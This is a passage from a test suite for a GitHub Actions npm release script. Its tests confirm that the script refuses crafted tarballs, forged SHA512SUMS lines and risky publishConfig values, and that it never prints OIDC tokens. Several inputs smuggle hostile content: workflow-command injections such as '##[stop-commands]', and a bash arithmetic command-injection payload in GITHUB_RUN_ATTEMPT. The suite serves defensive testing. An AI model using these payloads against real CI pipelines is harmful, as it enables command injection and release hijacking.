      expect(problemsOf(mutated(' --fetch-timeout=60000 --json', ' --fetch-timeout=600000 --json', 'stage'))).toContain(wanted);
      expect(
        problemsOf(mutated(' --cafile=null --fetch-timeout=60000 --json', ' --cafile=null --fetch-timeout=60000', 'stage')),
      ).toContain(wanted);
      expect(
        problemsOf(
          mutated(
            '              test "$SECONDS" -lt 780 || { echo "::error::$package ran out of time; this attempt may have staged packages: Re-run failed jobs"; exit 1; }\n',
            '',
            'stage',
          ),
        ),
      ).toContain(wanted);
      expect(problemsOf(mutated('-lt 780', '-lt 1500', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated('test "$attempt" -lt 3 ||', 'test "$attempt" -lt 30 ||', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated('|504)$ ||', '|504|403)$ ||', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated('[[ "$status" == 409 ]]', '[[ "$status" =~ ^4 ]]', 'stage'))).toContain(wanted);
      expect(
        problemsOf(
          mutated(
            '              attempt=$((attempt + 1))\n',
            '              attempt=$((attempt + 1))\n              npm stage list\n',
            'stage',
          ),
        ),
      ).toContain('it holds the OIDC token');
      expect(
        problemsOf(
          mutated(
            '              attempt=$((attempt + 1))\n',
            '              attempt=$((attempt + 1))\n              npm whoami\n',
            'stage',
          ),
        ),
      ).toContain(wanted);
    });

    it('takes the hash, the version and the dist-tag from the build job’s outputs', () => {
      const takes = 'takes SUMS, VERSION and DIST_TAG of the staging from the build job';

      expect(
        problemsOf(mutated('SUMS: ${{ needs.build.outputs.sums }}', 'SUMS: ${{ needs.build.outputs.version }}', 'stage')),
      ).toContain(takes);
      expect(problemsOf(mutated('VERSION: ${{ needs.build.outputs.version }}', 'VERSION: 1.0.0', 'stage'))).toContain(takes);
      expect(problemsOf(mutated('DIST_TAG: ${{ needs.build.outputs.dist-tag }}', 'DIST_TAG: latest', 'stage'))).toContain(takes);
      expect(problemsOf(mutated('TARBALLS: ${{ runner.temp }}/tarballs', 'TARBALLS: /tmp', 'stage'))).toContain(takes);
    });
  });

  describe('the shipped trust check of the staging job', () => {
    const script = runScripts(real.slice(cutStage, cut)).at(-1)!;
    const systemTar = spawnSync('which', ['tar'], { encoding: 'utf8' }).stdout.trim();
    const gnuTar = spawnSync('tar', ['--version'], { encoding: 'utf8' }).stdout.includes('GNU tar');
    const hasTools = ['jq', 'tar', 'sha512sum'].every((tool) => spawnSync(tool, ['--version']).status === 0);
    const IDENTITY = 'fake-github-id-token';
    const EXCHANGE_BODY = 'npm_fake-exchange-body';

    /**
     * A stand-in for curl that answers like GitHub's token endpoint and npm's exchange, and logs every call. A header sent with
     * `-H @-` is read from stdin and logged apart from the arguments. `FAIL` lists `<escaped name>=<code>` (`exit` = curl fails).
     */
    const curlStandIn = [
      '#!/bin/bash',
      'echo "curl $*" >> "$LOG"',
      'out=; stdin=; for ((i = 1; i <= $#; i++)); do if [[ "${!i}" == -o ]]; then j=$((i + 1)); out=${!j}; fi; if [[ "${!i}" == @- ]]; then stdin=1; fi; done',
      '[[ -n "$stdin" ]] && echo "stdin $(cat)" >> "$LOG"',
      'url=${!#}',
      'case "$url" in',
      `  *audience=npm:registry.npmjs.org) [[ -n "$NO_ID_TOKEN" ]] && exit 22; if [[ -n "$ID_BODY" ]]; then echo "$ID_BODY"; else echo '{"value":"${IDENTITY}"}'; fi ;;`,
      '  */oidc/token/exchange/package/*)',
      '    code=200; for entry in $FAIL; do [[ "$url" == */package/"${entry%%=*}" ]] && code=${entry#*=}; done',
      '    [[ "$code" == exit ]] && exit 7',
      `    body=\${EXCHANGE_ANSWER:-'{"token":"${EXCHANGE_BODY}"}'}`,
      '    if [[ -n "$out" && "$out" != - ]]; then echo "$body" > "$out"; else echo "$body"; fi',
      '    printf \'\\n%s\' "$code" ;;',
      '  *) exit 22 ;;',
      'esac',
      '',
    ].join('\n');

    interface Options {
      /** `<escaped name>=<code>`: the exchange answers `<code>` (`exit`: curl fails) instead of 200. */
      fail?: string[];
      /** The ID-token request fails (curl exits non-zero). */
      noIdToken?: boolean;
      /** The ID-token request answers this with exit 0. */
      idBody?: string;
      /** The body of the exchange answer (default: a JSON object with a token). */
      answer?: string;
      /** The first tarball is this file (named marmeon-1.0.0.tgz), whatever the manifest says. */
      rawTarball?: string;
      /** The first tarball has no package/package.json. */
      noManifest?: boolean;
      /** The text of the first tarball's package/package.json instead of the manifest. */
      manifestText?: string;
      /** The first tarball is stored under this file name (the manifest inside is the package's). */
      fileName?: string;
      /** SHA512SUMS as written by sha512sum, changed (its hash is the one the step is given). */
      rewriteSums?: (sums: string) => string;
      /** The `publishConfig` of the first tarball's manifest (absent when undefined). */
      publishConfig?: unknown;
      /** Appended to the hash the step gets as `$SUMS`. */
      sumsSuffix?: string;
      /** The value `$SECONDS` has when the script starts: a slow job. */
      seconds?: number;
      /**
       * What `npm stage publish` answers, call by call (the last answer repeats): `ok`, `badid`, `noid` and `wrongkey` (a success without a usable stage id), an npm error code (`E` and the HTTP status, `ETIMEDOUT`, …),
       * `garbage` (no JSON on stdout) or `nocode` (a JSON error without a code).
       */
      npm?: string[];
      /** The value `$SECONDS` has once the first `npm stage publish` has started: an upload that took the rest of the job's time. */
      lateAfterFirstStage?: number;
      /** `GITHUB_RUN_ATTEMPT` as the runner sets it (default `1`); `null`: not set at all. */
      runAttempt?: string | ((directory: string) => string) | null;
    }

    /**
     * `npm stage publish --json` as npm 11.19 prints it: JSON on stdout (an error under `error`, a success keyed by the package
     * name, with the stage id and the file list), the human lines on stderr, an error exits 1.
     */
    const npmStandIn = [
      '#!/bin/bash',
      'echo "npm $*" >> "$LOG"',
      'count=$(grep -c ^npm "$LOG")',
      'answer=$(sed -n "${count}p" <<< "$NPM_ANSWERS"); [[ -n "$answer" ]] || answer=$(tail -n 1 <<< "$NPM_ANSWERS")',
      'echo "npm notice Staging to https://registry.npmjs.org/ with tag latest and public access" >&2',
      'package=$(tar -xzOf "$3" package/package.json | jq -r .name)',
      'case "$answer" in',
      '  ok|"") jq -n --arg package "$package" \'{($package): {id: "x", stageId: "0b9f2c3e-5d1a-4e7b-8c6d-1a2b3c4d5e6f", integrity: "sha512-abc", files: [{path: "package.json"}]}}\' ;;',
      '  badid) jq -n --arg package "$package" \'{($package): {id: "x", stageId: "stage-id-123"}}\' ;;',
      '  wrongkey) jq -n \'{other: {stageId: "0b9f2c3e-5d1a-4e7b-8c6d-1a2b3c4d5e6f"}}\' ;;',
      '  upper) jq -n --arg package "$package" \'{($package): {id: "x", stageId: "0B9F2C3E-5D1A-4E7B-8C6D-1A2B3C4D5E6F"}}\' ;;',
      '  noid) jq -n --arg package "$package" \'{($package): {id: "x"}}\' ;;',
      '  garbage) echo "<html>bad gateway</html>"; exit 1 ;;',
      '  nocode) printf \'{"error":{"summary":"","detail":""}}\\n\'; exit 1 ;;',
      '  *) printf \'{\\n  "error": {\\n    "code": "%s",\\n    "summary": "%s POST https://registry.npmjs.org/-/stage/package/marmeon",\\n    "detail": ""\\n  }\\n}\\n\' "$answer" "$answer"; echo "npm error code $answer" >&2; exit 1 ;;',
      'esac',
      '',
    ].join('\n');

    /** Runs the step's script on tarballs of the packages; a package `[name, version]` has a tarball named after that version. */
    function stage(packages: Array<string | [string, string]>, options: Options = {}) {
      const directory = tempDir('marmeon-stage-trust-');
      const tarballs = join(directory, 'tarballs');
      const bin = join(directory, 'bin');

      mkdirSync(tarballs);
      mkdirSync(bin);
      const names: string[] = [];

      for (const [index, entry] of packages.entries()) {
        const [name, version] = typeof entry === 'string' ? [entry, '1.0.0'] : entry;
        const source = join(directory, `source-${index}`);

        mkdirSync(join(source, 'package'), { recursive: true });
        if (options.noManifest && index === 0) writeFileSync(join(source, 'package/README.md'), 'no manifest');
        if (options.manifestText !== undefined && index === 0)
          writeFileSync(join(source, 'package/package.json'), options.manifestText);
        else if (!(options.noManifest && index === 0))
          writeFileSync(
            join(source, 'package/package.json'),
            JSON.stringify({
              name,
              version,
              ...(index === 0 && options.publishConfig !== undefined ? { publishConfig: options.publishConfig } : {}),
            }),
          );
        const tarball =
          options.fileName !== undefined && index === 0
            ? options.fileName
            : `${name.replaceAll('@', '').replaceAll('/', '-').toLowerCase()}-${version}.tgz`;

        if (options.rawTarball !== undefined && index === 0) copyFileSync(options.rawTarball, join(tarballs, tarball));
        else
          expect(
            spawnSync('tar', [
              '-czf',
              join(tarballs, tarball),
              '-C',
              source,
              options.noManifest && index === 0 ? 'package/README.md' : 'package/package.json',
            ]).status,
          ).toBe(0);
        names.push(tarball);
      }

      const sums = (options.rewriteSums ?? ((text: string) => text))(
        spawnSync('sha512sum', names, { cwd: tarballs, encoding: 'utf8' }).stdout,
      );

      writeFileSync(join(tarballs, 'SHA512SUMS'), sums);
      const log = join(directory, 'calls.log');

      writeFileSync(log, '');
      writeFileSync(join(bin, 'curl'), curlStandIn, { mode: 0o755 });
      if (!gnuTar) {
        // bsdtar has no -i: the stand-in drops it, so a macOS run exercises the step with the same listing and extraction.
        writeFileSync(
          join(bin, 'tar'),
          `#!/bin/bash\nargs=("$@")\ncase "$1" in -tizf) args[0]=-tzf ;; -tvizf) args[0]=-tvzf ;; -xizOf) args[0]=-xzOf ;; esac\nexec ${systemTar} "\${args[@]}"\n`,
          { mode: 0o755 },
        );
      }

      writeFileSync(join(bin, 'npm'), npmStandIn, { mode: 0o755 });
      writeFileSync(join(bin, 'sleep'), '#!/bin/bash\necho "sleep $*" >> "$LOG"\n', { mode: 0o755 });
      // A DEBUG trap in front of the script moves `$SECONDS` when the first npm call starts: the stand-ins do not take time.
      const late =
        options.lateAfterFirstStage === undefined
          ? ''
          : `trap '[[ "$BASH_COMMAND" == *"npm stage publish"* && -z "$LATE_DONE" ]] && { LATE_DONE=1; SECONDS=${options.lateAfterFirstStage}; }; true' DEBUG\n`;
      const result = spawnSync('bash', ['-e', '-c', `${late}${script}`], {
        cwd: directory,
        timeout: 30_000, // a loop that never ends fails the test instead of hanging
        encoding: 'utf8',
        env: {
          PATH: `${bin}:${process.env.PATH}`,
          LOG: log,
          ...(options.runAttempt === null
            ? {}
            : {
                GITHUB_RUN_ATTEMPT:
                  typeof options.runAttempt === 'function' ? options.runAttempt(directory) : (options.runAttempt ?? '1'),
              }),
          NPM_ANSWERS: (options.npm ?? []).join('\n'),
          FAIL: (options.fail ?? []).join(' '),
          NO_ID_TOKEN: options.noIdToken ? 'yes' : '',
          ...(options.seconds === undefined ? {} : { SECONDS: String(options.seconds) }),
          ID_BODY: options.idBody ?? '',
          EXCHANGE_ANSWER: options.answer ?? '',
          RUNNER_TEMP: directory,
          TARBALLS: tarballs,
          SUMS: spawnSync('sha512sum', { input: sums, encoding: 'utf8' }).stdout.split(' ')[0]! + (options.sumsSuffix ?? ''),
          VERSION: '1.0.0',
          DIST_TAG: 'latest',
          ACTIONS_ID_TOKEN_REQUEST_URL: 'https://token.actions.example/token?api=1',
          ACTIONS_ID_TOKEN_REQUEST_TOKEN: 'fake-request-token',
        },
      });
      const calls = readFileSync(log, 'utf8')
        .split('\n')
        .filter((line) => line !== '');

      return { result, calls, names, tarballs, directory };
    }

    /** An npm error code of an HTTP status: the repository rules take a letter and three digits for a decision number. */
    const E = (status: number) => `E${status}`;
    const exchanges = (calls: string[]) =>
      calls.filter((call) => call.startsWith('curl ') && call.includes('/oidc/token/exchange/'));
    const staged = (calls: string[]) => calls.filter((call) => call.startsWith('npm '));
    const slept = (calls: string[]) => calls.filter((call) => call.startsWith('sleep '));
    const warningsOf = (stdout: string) => stdout.split('\n').filter((line) => line.startsWith('::warning::'));
    const noticesOf = (stdout: string) => stdout.split('\n').filter((line) => line.startsWith('::notice::'));
    const errorsOf = (stdout: string) => stdout.split('\n').filter((line) => line.startsWith('::error::'));
    const TRUST = 'has no working trusted publisher';
    const ASK = 'could not ask the registry';

    it.skipIf(!hasTools)('stages nothing when packages have no trust, and names every one without it', () => {
      const { result, calls } = stage(['marmeon', '@marmeon/alpha', '@marmeon/beta'], {
        fail: ['@marmeon%2Falpha=404', '@marmeon%2Fbeta=404'],
      });

      expect(result.status).not.toBe(0);
      const errors = errorsOf(result.stdout);

      expect(errors).toHaveLength(2);
      expect(errors[0]).toContain('@marmeon/alpha');
      expect(errors[0]).toContain('(exchange: 404)');
      expect(errors[0]).toContain(
        'npm trust github @marmeon/alpha --repository marmeon/marmeon --file release.yml --environment npm-release --allow-stage-publish',
      );
      expect(errors[1]).toContain('@marmeon/beta');
      expect(exchanges(calls)).toHaveLength(3);
      expect(staged(calls)).toEqual([]);
    });

    it.skipIf(!hasTools)(
      'stages every tarball once, in order, when every exchange answers 2xx, each with its own ID token request',
      () => {
        const { result, calls, names, tarballs } = stage(['marmeon', '@marmeon/alpha']);

        expect(result.status, result.stderr).toBe(0);
        expect(staged(calls)).toEqual(
          names.map(
            (name) =>
              `npm stage publish ${tarballs}/${name} --provenance --access public --tag=latest --registry=https://registry.npmjs.org/ --@marmeon:registry=https://registry.npmjs.org/ --scope=@marmeon --strict-ssl=true --proxy=null --https-proxy=null --cafile=null --fetch-timeout=60000 --json`,
          ),
        );
        expect(calls.filter((call) => call.includes('audience=npm:registry.npmjs.org'))).toHaveLength(2);
        expect(exchanges(calls)).toEqual([
          expect.stringContaining('https://registry.npmjs.org/-/npm/v1/oidc/token/exchange/package/marmeon'),
          expect.stringContaining('https://registry.npmjs.org/-/npm/v1/oidc/token/exchange/package/@marmeon%2Falpha'),
        ]);
        for (const call of calls.filter((line) => line.startsWith('curl '))) expect(call).toMatch(/^curl -q --proto =https -sS /);
        expect(calls).toContain('stdin Authorization: Bearer fake-request-token');
        expect(calls).toContain(`stdin Authorization: Bearer ${IDENTITY}`);
      },
    );

    it.skipIf(!hasTools)('keeps both credentials off every command line', () => {
      const { calls } = stage(['marmeon', '@marmeon/alpha'], { fail: ['marmeon=404'] });
      const arguments_ = calls.filter((call) => call.startsWith('curl '));

      expect(arguments_.length).toBeGreaterThan(0);
      for (const call of arguments_) {
        expect(call).not.toContain('Bearer');
        expect(call).not.toContain(IDENTITY);
        expect(call).not.toContain('fake-request-token');
      }
    });

    it.skipIf(!hasTools)('refuses a tarball whose name is not ours, first or last, and stages nothing', () => {
      for (const name of ['evil', '@other/pkg', '@marmeon/UPPER', 'marmeon/../x']) {
        const first = stage([name, 'marmeon']);

        expect(first.result.status, name).not.toBe(0);
        expect(first.result.stdout, name).toContain('::error::');
        expect(exchanges(first.calls), name).toEqual([]);
        expect(staged(first.calls), name).toEqual([]);
        const last = stage(['marmeon', name]);

        expect(last.result.status, name).not.toBe(0);
        expect(last.result.stdout, name).toContain('is not one of ours');
        expect(staged(last.calls), name).toEqual([]);
      }
    });

    it.skipIf(!hasTools)('refuses a tarball of another version before anything is staged, also the second one', () => {
      const { result, calls } = stage(['marmeon', ['@marmeon/alpha', '2.0.0']]);

      expect(result.status).not.toBe(0);
      expect(result.stdout).toContain('::error::marmeon-alpha-2.0.0.tgz is not a tarball of version 1.0.0');
      expect(staged(calls)).toEqual([]);
    });

    it.skipIf(!hasTools)(
      'refuses a tarball without package/package.json, and a manifest without a name, and stages nothing',
      () => {
        const missing = stage(['marmeon', '@marmeon/alpha'], { noManifest: true });

        expect(missing.result.status).not.toBe(0);
        expect(errorsOf(missing.result.stdout)).toEqual([
          '::error::marmeon-1.0.0.tgz is not a tarball the stage job accepts; this attempt staged nothing',
        ]);
        for (const manifestText of ['not json', '{"version":"1.0.0"}', '{"name":{"a":1}}', '[]']) {
          const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { manifestText });

          expect(result.status, manifestText).not.toBe(0);
          expect(errorsOf(result.stdout), manifestText).toEqual([
            '::error::marmeon-1.0.0.tgz holds a package name that is not one of ours',
          ]);
          expect(exchanges(calls), manifestText).toEqual([]);
          expect(staged(calls), manifestText).toEqual([]);
        }
      },
    );

    it.skipIf(!hasTools)('counts a 2xx whose body has no token as a failed exchange, and never prints a token', () => {
      for (const answer of ['{}', 'not json', '{"token":""}', '{"token":5}', '[]', '"x"', '{"other":"npm_fake-exchange-body"}']) {
        const { result, calls } = stage(['marmeon'], { answer });

        expect(result.status, answer).not.toBe(0);
        expect(errorsOf(result.stdout), answer).toEqual([
          expect.stringContaining(`${ASK} (exchange: 200-without-token); this attempt staged nothing: Re-run failed jobs`),
        ]);
        expect(staged(calls), answer).toEqual([]);
        expect(`${result.stdout}${result.stderr}`, answer).not.toContain(EXCHANGE_BODY);
      }
    });

    it.skipIf(!hasTools)('prints neither the exchange body nor the ID token, in no line of stdout or stderr', () => {
      for (const options of [{}, { fail: ['marmeon=404'] }, { fail: ['marmeon=exit'] }, { answer: '{}' }]) {
        const { result } = stage(['marmeon', '@marmeon/alpha'], options);
        const output = `${result.stdout}\n${result.stderr}`;

        expect(output, JSON.stringify(options)).not.toContain(EXCHANGE_BODY);
        expect(output, JSON.stringify(options)).not.toContain(IDENTITY);
        expect(output, JSON.stringify(options)).not.toContain('add-mask');
      }
    });

    it.skipIf(!hasTools)('refuses a file name that could switch off the runner’s commands, before any command prints it', () => {
      for (const fileName of [
        '##[stop-commands]tok-marmeon-1.0.0.tgz',
        'MARMEON-1.0.0.tgz',
        'marmeon 1.0.0.tgz',
        'marmeon-1.0.0.tar',
      ]) {
        const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { fileName });
        const output = `${result.stdout}\n${result.stderr}`;

        expect(result.status, fileName).not.toBe(0);
        expect(errorsOf(result.stdout), fileName).toEqual([
          '::error::SHA512SUMS has a line that is not a hash and a tarball name',
        ]);
        expect(output, fileName).not.toContain(fileName);
        expect(output, fileName).not.toContain('stop-commands');
        expect(output, fileName).not.toContain(IDENTITY);
        expect(calls, fileName).toEqual([]);
      }
    });

    it.skipIf(!hasTools)('refuses a hash of SHA512SUMS that is more than a hash, before anything is printed or called', () => {
      for (const suffix of ['  ##[stop-commands]tok', '  ::error::forged']) {
        const { result, calls } = stage(['marmeon'], { sumsSuffix: suffix });
        const output = `${result.stdout}\n${result.stderr}`;

        expect(result.status, suffix).not.toBe(0);
        expect(errorsOf(result.stdout), suffix).toEqual([
          "::error::the build job's hash of SHA512SUMS is not a SHA-512 hash; this attempt staged nothing",
        ]);
        expect(output, suffix).not.toContain('stop-commands');
        expect(output, suffix).not.toContain('forged');
        expect(calls, suffix).toEqual([]);
      }
    });

    it.skipIf(!hasTools)('refuses a publishConfig that carries more than access and provenance, before any exchange', () => {
      const bad: unknown[] = [
        { registry: 'https://registry.example' },
        { 'https-proxy': 'http://proxy.example' },
        { 'strict-ssl': false },
        { '@marmeon:registry': 'https://registry.example' },
        { '//host/:_authToken': 'x' },
        { 'fetch-retries': 9 },
        { access: 'restricted' },
        { provenance: false },
        { access: 'public', provenance: true, registry: 'https://registry.example' },
        { access: 'public', provenance: true, exports: {} },
        { access: ['public'] },
        'registry=https://registry.example',
        null,
        [],
        5,
      ];

      for (const publishConfig of bad) {
        const label = JSON.stringify(publishConfig);
        const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { publishConfig });

        expect(result.status, label).not.toBe(0);
        expect(errorsOf(result.stdout), label).toEqual([
          '::error::marmeon has a publishConfig the stage job does not accept; this attempt staged nothing',
        ]);
        expect(calls, label).toEqual([]);
      }
    });

    it.skipIf(!hasTools)('lets the publishConfig of a packed package pass: access and provenance, either alone, or none', () => {
      for (const publishConfig of [
        { access: 'public', provenance: true },
        { access: 'public' },
        { provenance: true },
        {},
        undefined,
      ]) {
        const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { publishConfig });

        expect(result.status, JSON.stringify(publishConfig) + result.stdout).toBe(0);
        expect(staged(calls)).toHaveLength(2);
      }
    });

    /** Writes the tarballs of the attacks and the real shape into a directory (Python's tarfile writes what GNU tar and node-tar read differently). */
    const crafted = (() => {
      const hasPython = spawnSync('python3', ['--version']).status === 0;
      const directory = hasPython ? tempDir('marmeon-stage-craft-') : '';

      if (hasPython) {
        writeFileSync(join(directory, 'make.py'), CRAFT_PYTHON);
        expect(spawnSync('python3', ['-I', join(directory, 'make.py'), directory], { encoding: 'utf8' }).status).toBe(0);
      }

      return { hasPython, file: (name: string) => join(directory, `${name}.tgz`) };
    })();

    it.skipIf(!hasTools || !crafted.hasPython)(
      'refuses a tarball npm could read another manifest from, before any exchange',
      () => {
        const attacks = [
          'other-dir',
          'upper',
          'dot',
          'long',
          'pax',
          'twice',
          'doubleslash',
          'dotdot',
          'symlink',
          ...(gnuTar ? ['zeroblock'] : []),
        ];

        for (const attack of attacks) {
          const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { rawTarball: crafted.file(attack) });

          expect(result.status, attack).not.toBe(0);
          expect(errorsOf(result.stdout), attack).toEqual([
            '::error::marmeon-1.0.0.tgz is not a tarball the stage job accepts; this attempt staged nothing',
          ]);
          expect(calls, attack).toEqual([]);
        }
      },
    );

    it.skipIf(!hasTools || !crafted.hasPython)(
      'accepts a tarball of the real shape: plain files below package/, one package/package.json',
      () => {
        const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { rawTarball: crafted.file('plain') });

        expect(result.status, result.stdout).toBe(0);
        expect(staged(calls)).toHaveLength(2);
      },
    );

    it.skipIf(!hasTools)('refuses a SHA512SUMS line that is not a full lower-case hash, two spaces and a tarball name', () => {
      const rewrites: Array<(sums: string) => string> = [
        (sums) => sums.replace(/^[0-9a-f]/, ''),
        (sums) => sums.replace('  ', ' '),
        (sums) => sums.replace(/^[0-9a-f]/, () => 'A'),
        (sums) => `${sums}\n`,
        (sums) => sums.replace('.tgz', '.tgz '),
      ];

      for (const [index, rewriteSums] of rewrites.entries()) {
        const { result, calls } = stage(['marmeon'], { rewriteSums });

        expect(result.status, String(index)).not.toBe(0);
        expect(errorsOf(result.stdout), String(index)).toEqual([
          '::error::SHA512SUMS has a line that is not a hash and a tarball name',
        ]);
        expect(calls, String(index)).toEqual([]);
      }
    });

    it.skipIf(!hasTools)('stops after a slow trust check, before the first stage, and keeps quiet about the files', () => {
      for (const seconds of [300, 1000]) {
        const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { seconds });

        expect(result.status, String(seconds)).not.toBe(0);
        expect(errorsOf(result.stdout)[0], String(seconds)).toMatch(
          /^::error::the trust check took \d+ seconds; this attempt staged nothing: Re-run failed jobs$/,
        );
        expect(exchanges(calls), String(seconds)).toHaveLength(2);
        expect(staged(calls), String(seconds)).toEqual([]);
      }

      const inTime = stage(['marmeon', '@marmeon/alpha'], { seconds: 200 });

      expect(inTime.result.status, inTime.result.stderr).toBe(0);
      expect(staged(inTime.calls)).toHaveLength(2);
    });

    it.skipIf(!hasTools)('skips a tarball the registry answers 409 for, stages the rest and counts the skip', () => {
      const { result, calls, names } = stage(['marmeon', '@marmeon/alpha', '@marmeon/beta'], {
        npm: ['ok', E(409), 'ok'],
        runAttempt: '2',
      });

      expect(result.status, result.stderr).toBe(0);
      expect(staged(calls)).toHaveLength(3);
      expect(staged(calls)[2]).toContain(names[2]);
      expect(warningsOf(result.stdout)).toEqual([
        "::warning::@marmeon/alpha@1.0.0 was staged before (the registry answered 409); skipped, pnpm release:verify shows whether it is this run's tarball",
      ]);
      expect(noticesOf(result.stdout)).toEqual([
        expect.stringContaining(
          '1 package(s) were staged before this attempt and skipped: pnpm release:verify must pass before you approve',
        ),
      ]);
      expect(errorsOf(result.stdout)).toEqual([]);
      expect(slept(calls)).toEqual([]);
    });

    it.skipIf(!hasTools)(
      'stops on a 409 at the first try of a first attempt: the version was there before this run, and no tarball after it is tried',
      () => {
        const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { npm: [E(409)], runAttempt: '1' });

        expect(result.status).not.toBe(0);
        expect(staged(calls)).toHaveLength(1);
        expect(slept(calls)).toEqual([]);
        expect(errorsOf(result.stdout)).toEqual([
          expect.stringContaining('marmeon@1.0.0 is on the registry already: it was staged or rejected before this run'),
        ]);
        expect(errorsOf(result.stdout)[0]).toContain('do not re-run: a re-run skips it and tags v1.0.0');
        expect(warningsOf(result.stdout)).toEqual([]);
        expect(noticesOf(result.stdout)).toEqual([]);
      },
    );

    it.skipIf(!hasTools)('skips a 409 at the first try of a re-run, where an earlier attempt may have staged the tarball', () => {
      const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { npm: [E(409), 'ok'], runAttempt: '2' });

      expect(result.status, result.stderr).toBe(0);
      expect(staged(calls)).toHaveLength(2);
      expect(warningsOf(result.stdout)).toHaveLength(1);
    });

    it.skipIf(!hasTools)(
      'skips a 409 after an error that leaves the POST uncertain, in a first attempt: the lost answer was this run’s upload',
      () => {
        for (const first of [
          'ETIMEDOUT',
          'ECONNRESET',
          'EPIPE',
          'ERR_SOCKET_TIMEOUT',
          'FETCH_ERROR',
          'ECONNECTIONTIMEOUT',
          'EIDLETIMEOUT',
          'ERESPONSETIMEOUT',
          'ETRANSFERTIMEOUT',
          E(500),
          E(502),
          E(503),
          E(504),
        ]) {
          const { result, calls } = stage(['marmeon'], { npm: [first, E(409)], runAttempt: '1' });

          expect(result.status, first).toBe(0);
          expect(staged(calls), first).toHaveLength(2);
          expect(warningsOf(result.stdout), first).toHaveLength(1);
        }
      },
    );

    it.skipIf(!hasTools)('does not carry the uncertainty of one tarball over to the next', () => {
      const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { npm: ['ETIMEDOUT', 'ok', E(409)], runAttempt: '1' });

      expect(result.status).not.toBe(0);
      expect(staged(calls)).toHaveLength(3);
      expect(errorsOf(result.stdout)).toEqual([expect.stringContaining('@marmeon/alpha@1.0.0 is on the registry already')]);
      expect(warningsOf(result.stdout)).toEqual([]);
    });

    it.skipIf(!hasTools)(
      'stops on a 409 after an error that never reached the POST, in a first attempt, and says a re-run would skip it',
      () => {
        for (const first of ['ENEEDAUTH', E(429), 'ECONNREFUSED', 'ENOTFOUND', 'EAI_AGAIN']) {
          const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { npm: [first, E(409)], runAttempt: '1' });

          expect(result.status, first).not.toBe(0);
          expect(staged(calls), first).toHaveLength(2);
          expect(errorsOf(result.stdout), first).toEqual([
            expect.stringContaining('do not re-run: a re-run skips it and tags v1.0.0'),
          ]);
          expect(warningsOf(result.stdout), first).toEqual([]);
        }

        const retried = stage(['marmeon'], { npm: ['ENEEDAUTH', E(409)], runAttempt: '2' });

        expect(retried.result.status, retried.result.stderr).toBe(0);
      },
    );

    it.skipIf(!hasTools)('counts a missing or garbled GITHUB_RUN_ATTEMPT as the first attempt', () => {
      // The payload runs a command if the value ever reaches bash's arithmetic: the guard keeps it out.
      const payload = (directory: string) => `a[$(touch ${directory}/injected)]`;

      for (const runAttempt of [null, '', 'abc', '2x', '-3', '0', '1234567', '9999999', payload]) {
        const { result, calls, directory } = stage(['marmeon', '@marmeon/alpha'], { npm: [E(409)], runAttempt });
        const label = typeof runAttempt === 'function' ? 'payload' : String(runAttempt);

        expect(existsSync(join(directory, 'injected')), label).toBe(false);
        expect(result.status, label).not.toBe(0);
        expect(staged(calls), label).toHaveLength(1);
        expect(errorsOf(result.stdout), label).toEqual([expect.stringContaining('is on the registry already')]);
      }
    });

    it.skipIf(!hasTools)(
      'prints no notice when nothing was skipped, and one marker line per package with the stage id, nothing of npm’s JSON',
      () => {
        const { result } = stage(['marmeon', '@marmeon/alpha']);

        expect(result.status).toBe(0);
        expect(noticesOf(result.stdout)).toEqual([]);
        expect(warningsOf(result.stdout)).toEqual([]);
        expect(result.stdout.split('\n').filter((line) => line.startsWith('+ '))).toEqual([
          '+ marmeon@1.0.0 (staged with id 0b9f2c3e-5d1a-4e7b-8c6d-1a2b3c4d5e6f)',
          '+ @marmeon/alpha@1.0.0 (staged with id 0b9f2c3e-5d1a-4e7b-8c6d-1a2b3c4d5e6f)',
        ]);
        for (const part of ['"files"', '"integrity"', 'package.json', 'sha512-abc'])
          expect(result.stdout, part).not.toContain(part);
      },
    );

    it.skipIf(!hasTools)('tries a transient error again after a wait and stages the rest', () => {
      const { result, calls, names } = stage(['marmeon', '@marmeon/alpha'], { npm: [E(503), 'ok', 'ok'] });

      expect(result.status, result.stderr).toBe(0);
      expect(staged(calls).map((call) => call.split(' ')[3]!.split('/').pop())).toEqual([names[0], names[0], names[1]]);
      expect(slept(calls)).toEqual(['sleep 15']);
      expect(errorsOf(result.stdout)).toEqual([]);
    });

    it.skipIf(!hasTools)('retries every code that passes, and waits 15 then 45 seconds', () => {
      for (const code of [
        E(429),
        E(500),
        E(502),
        E(503),
        E(504),
        'ETIMEDOUT',
        'ECONNRESET',
        'ECONNREFUSED',
        'EAI_AGAIN',
        'ENOTFOUND',
        'EPIPE',
        'ERR_SOCKET_TIMEOUT',
        'FETCH_ERROR',
        'ENEEDAUTH',
        'ECONNECTIONTIMEOUT',
        'EIDLETIMEOUT',
        'ERESPONSETIMEOUT',
        'ETRANSFERTIMEOUT',
      ]) {
        const { result, calls } = stage(['marmeon'], { npm: [code, code, 'ok'] });

        expect(result.status, code).toBe(0);
        expect(staged(calls), code).toHaveLength(3);
        expect(slept(calls), code).toEqual(['sleep 15', 'sleep 45']);
      }
    });

    it.skipIf(!hasTools)(
      'takes the code npm reports for an expired fetch timeout as transient: a retry, and a 409 after it is a skip',
      () => {
        const again = stage(['marmeon', '@marmeon/alpha'], { npm: ['FETCH_ERROR', 'ok', 'ok'] });

        expect(again.result.status, again.result.stderr).toBe(0);
        expect(staged(again.calls)).toHaveLength(3);
        expect(slept(again.calls)).toEqual(['sleep 15']);
        const landed = stage(['marmeon'], { npm: ['FETCH_ERROR', E(409)] });

        expect(landed.result.status, landed.result.stderr).toBe(0);
        expect(staged(landed.calls)).toHaveLength(2);
        expect(warningsOf(landed.result.stdout)).toEqual([expect.stringContaining('marmeon@1.0.0 was staged before')]);
      },
    );

